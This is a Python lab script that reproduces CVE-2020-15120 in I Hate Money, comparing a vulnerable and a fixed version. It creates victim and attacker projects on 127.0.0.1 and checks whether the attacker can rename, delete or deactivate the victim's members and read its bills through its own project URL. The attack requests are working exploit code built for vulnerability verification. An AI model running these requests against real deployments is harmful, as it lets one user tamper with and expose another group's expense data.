"""Reproduce CVE-2020-15120 (GHSA-67j9-c52g-w2q9) in I Hate Money, on this machine only.

A member of one project can edit and delete members of another project, and reach its bills.

    python -I -X utf8 test_ihatemoney.py http://127.0.0.1:18101    (4.1.4, vulnerable)
    python -I -X utf8 test_ihatemoney.py http://127.0.0.1:18102    (4.1.5, fixed)

Each check creates its own victim and attacker projects, with random names and passwords, in
separate cookie jars. What happened is always read back as the victim: from the victim's logged-in
page and from the API with the victim's own login. Status codes are printed but never decide a
verdict. Verdicts are defined in lab/PROTOCOL.md.
"""

import base64
import html
import http.cookiejar
import json
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request


class Inconclusive(Exception):
    """The app or one of the controls did not work, so the attack result would mean nothing."""


def require(condition, message):
    if not condition:
        raise Inconclusive(message)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args):
        return None


class User:
    """One browser session, logged in to one project that it created."""

    def __init__(self, base, role):
        self.base = base
        self.role = role
        self.project = f"{role}-{secrets.token_hex(5)}"
        self.password = secrets.token_urlsafe(12)
        self.opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({}),
            NoRedirect,
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
        )
        self.post("/create", self.token("/create"), {
            "id": self.project,
            "name": self.project,
            "password": self.password,
            "contact_email": f"{role}@example.invalid",
        })
        status, _ = self.get(self.url("/"))
        require(status == 200, f"{role} could not create a project (HTTP {status})")

    def url(self, path):
        return f"/{self.project}{path}"

    def request(self, path, data=None, headers=None):
        body = None if data is None else urllib.parse.urlencode(data, doseq=True).encode()
        request = urllib.request.Request(
            self.base + path, data=body, headers={"Accept-Language": "en", **(headers or {})})
        try:
            with self.opener.open(request, timeout=15) as response:
                return response.status, response.read().decode()
        except urllib.error.HTTPError as error:
            with error:
                return error.code, error.read().decode()

    def get(self, path):
        return self.request(path)

    def token(self, path=None):
        """Take the CSRF token from a form on a page this user can open, as a browser would.

        The app ties the token to the session, not to one form. Reading it from the user's own
        page means a refusal can never be caused by a missing token.
        """
        _, page = self.get(path or self.url("/"))
        for tag in re.findall(r"<input[^>]*>", page):
            if 'name="csrf_token"' in tag:
                return html.unescape(re.search(r'value="([^"]*)"', tag).group(1))
        raise Inconclusive(f"no CSRF token on {path or self.url('/')}")

    def post(self, path, token, data):
        return self.request(path, {"csrf_token": token, **data})[0]

    # Ordinary actions on this user's own project.

    def add_member(self, name):
        self.post(self.url("/members/add"), self.token(), {"name": name, "weight": "1"})
        ids = [i for i, m in self.members().items() if m["name"] == name]
        require(len(ids) == 1, f"{self.role} could not add a member")
        return ids[0]

    def add_bill(self, what, payer, owers):
        self.post(self.url("/add"), self.token(), {
            "date": "2020-06-15", "what": what, "payer": payer, "payed_for": owers,
            "amount": "42.50", "submit": "Submit",
        })
        ids = [i for i, b in self.bills().items() if b["what"] == what]
        require(len(ids) == 1, f"{self.role} could not add a bill")
        return ids[0]

    # Attempts on a member id, always through this user's own project URL.

    def edit_member(self, member_id, name, weight):
        return self.post(self.url(f"/members/{member_id}/edit"), self.token(),
                         {"name": name, "weight": weight})

    def delete_member(self, member_id):
        return self.post(self.url(f"/members/{member_id}/delete"), self.token(), {})

    # Read-back as this user.

    def api(self, kind):
        login = base64.b64encode(f"{self.project}:{self.password}".encode()).decode()
        status, body = self.request(
            f"/api/projects/{self.project}/{kind}", headers={"Authorization": f"Basic {login}"})
        require(status == 200, f"{self.role} could not read its own {kind} (HTTP {status})")
        return {item["id"]: item for item in json.loads(body)}

    def members(self):
        """{id: {name, weight, activated}}, with the API and the web page required to agree."""
        members = {
            i: {k: m[k] for k in ("name", "weight", "activated")}
            for i, m in self.api("members").items()
        }
        status, page = self.get(self.url("/"))
        require(status == 200, f"{self.role} could not open its own project (HTTP {status})")
        shown = {}
        for i, action, row in re.findall(
                r'<tr id="bal-member-(\d+)" action=(\w+)>(.*?)</tr>', page, re.S):
            name = re.search(r'class="balance-name">\s*(.*?)\s*<span', row, re.S).group(1)
            shown[int(i)] = (html.unescape(name), action == "delete")
        # The page hides a deactivated member whose balance is zero, so it may show fewer.
        for i, m in members.items():
            require(shown.get(i, None if m["activated"] else (m["name"], False))
                    == (m["name"], m["activated"]), f"page and API disagree on member {i}")
        require(set(shown) <= set(members), "page shows members the API does not")
        return members

    def bills(self):
        """{id: {what, amount}}, with the API and the web page required to agree."""
        bills = {i: {k: b[k] for k in ("what", "amount")} for i, b in self.api("bills").items()}
        _, page = self.get(self.url("/"))
        rows = re.findall(r'<tr owers="[^"]*" payer="\d+">(.*?)</tr>', page, re.S)
        require(len(rows) == len(bills), f"page and API disagree on the bills of {self.role}")
        for bill in bills.values():
            require(any(html.escape(bill["what"]) in row for row in rows),
                    f"page and API disagree on the bills of {self.role}")
        return bills


def show(label, value):
    print(f"    {label}: {value}")


def setup(base):
    """A victim project with members and a bill, and an attacker project with its own member."""
    victim, attacker = User(base, "victim"), User(base, "attacker")
    ids = {name: victim.add_member(name) for name in ("payer", "ower", "nobill", "spare")}
    bill = victim.add_bill(f"secret-{secrets.token_hex(6)}", ids["payer"],
                           [ids["payer"], ids["ower"]])
    own = attacker.add_member("mallory")
    show("projects", f"victim={victim.project} attacker={attacker.project}")

    # The attacker's session, token and forms must work, or "nothing happened" proves nothing.
    attacker.edit_member(own, "mallory2", "1")
    require(attacker.members()[own]["name"] == "mallory2", "attacker cannot edit its own member")
    status, _ = attacker.get(victim.url("/"))
    require(status == 303, "attacker is not locked out of the victim's project URL")
    require(not set(victim.members()) & set(attacker.members()), "projects share a member")
    return victim, attacker, ids, bill


def check_edit(base):
    """(a) edit a victim member through the attacker's project URL"""
    victim, attacker, ids, _ = setup(base)
    target = ids["ower"]

    victim.edit_member(target, "owner-renamed", "2")
    before = victim.members()
    require(before[target] == {"name": "owner-renamed", "weight": 2.0, "activated": True},
            "owner could not edit its own member")
    show("owner control", f"victim edited member {target}: {before[target]}")

    status, page = attacker.get(attacker.url(f"/members/{target}/edit"))
    show("attacker opens the edit page",
         f"HTTP {status}, victim member's name shown: {'owner-renamed' in page}")
    status = attacker.edit_member(target, "hacked", "7")
    show("attack", f"POST /<attacker>/members/{target}/edit name=hacked weight=7 -> HTTP {status}")

    after = victim.members()
    show("victim reads member before", before[target])
    show("victim reads member after", after.get(target, "GONE from the victim's project"))
    show("attacker's project now holds it", attacker.members().get(target, "no"))
    return before != after


def check_delete(base):
    """(b1) delete a victim member that has no bills, through the attacker's project URL"""
    victim, attacker, ids, _ = setup(base)

    victim.delete_member(ids["spare"])
    before = victim.members()
    require(ids["spare"] not in before, "owner could not delete its own member")
    show("owner control", f"victim deleted its own member {ids['spare']}: gone")

    target = ids["nobill"]
    status = attacker.delete_member(target)
    show("attack", f"POST /<attacker>/members/{target}/delete -> HTTP {status}")

    after = victim.members()
    show("victim reads member before", before[target])
    show("victim reads member after", after.get(target, "GONE from the victim's project"))
    return before != after


def check_deactivate(base):
    """(b2) deactivate a victim member that has a bill, through the attacker's project URL"""
    victim, attacker, ids, _ = setup(base)

    victim.delete_member(ids["ower"])
    before = victim.members()
    require(before[ids["ower"]]["activated"] is False, "owner could not deactivate its own member")
    show("owner control", f"victim deactivated its own member {ids['ower']}: {before[ids['ower']]}")

    target = ids["payer"]
    status = attacker.delete_member(target)
    show("attack", f"POST /<attacker>/members/{target}/delete -> HTTP {status}")

    after = victim.members()
    show("victim reads member before", before[target])
    show("victim reads member after", after.get(target, "GONE from the victim's project"))
    return before != after


def check_bills(base):
    """(c) read a victim bill, by taking over the member who paid it"""
    victim, attacker, ids, bill = setup(base)
    before = victim.bills()
    secret = before[bill]["what"]

    status, page = victim.get(victim.url(f"/edit/{bill}"))
    require(secret in page, "owner could not open its own bill")
    show("owner control", f"victim opened its own bill {bill}: HTTP {status}, text shown")

    status, page = attacker.get(attacker.url(f"/edit/{bill}"))
    require(secret not in page and bill not in attacker.bills(),
            "attacker could already read the bill before the attack")
    show("attacker opens the bill before", f"HTTP {status}, secret text shown: False")

    status = attacker.edit_member(ids["payer"], "hacked", "1")
    show("attack", f"POST /<attacker>/members/{ids['payer']}/edit name=hacked -> HTTP {status}")

    status, page = attacker.get(attacker.url(f"/edit/{bill}"))
    exposed = secret in page and attacker.bills().get(bill, {}).get("what") == secret
    show("attacker opens the bill after", f"HTTP {status}, secret text shown: {secret in page}")
    after = victim.bills()
    show("victim reads bill before", before[bill])
    show("victim reads bill after", after.get(bill, "GONE from the victim's project"))
    return exposed or before != after


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: test_ihatemoney.py http://127.0.0.1:PORT")
    base = sys.argv[1].rstrip("/")
    if urllib.parse.urlsplit(base).hostname != "127.0.0.1":
        sys.exit("refusing to run: the lab only tests http://127.0.0.1:PORT")

    verdicts = []
    for check in (check_edit, check_delete, check_deactivate, check_bills):
        print(check.__doc__)
        try:
            verdict = "VULNERABLE" if check(base) else "BLOCKED"
        except Exception as error:  # any failure means no result, never BLOCKED
            show("problem", f"{type(error).__name__}: {error}")
            verdict = "INCONCLUSIVE"
        verdicts.append((verdict, check.__doc__))

    print(f"\nVerdicts for {base}")
    for verdict, name in verdicts:
        print(f"{verdict:<13} {name}")


if __name__ == "__main__":
    main()
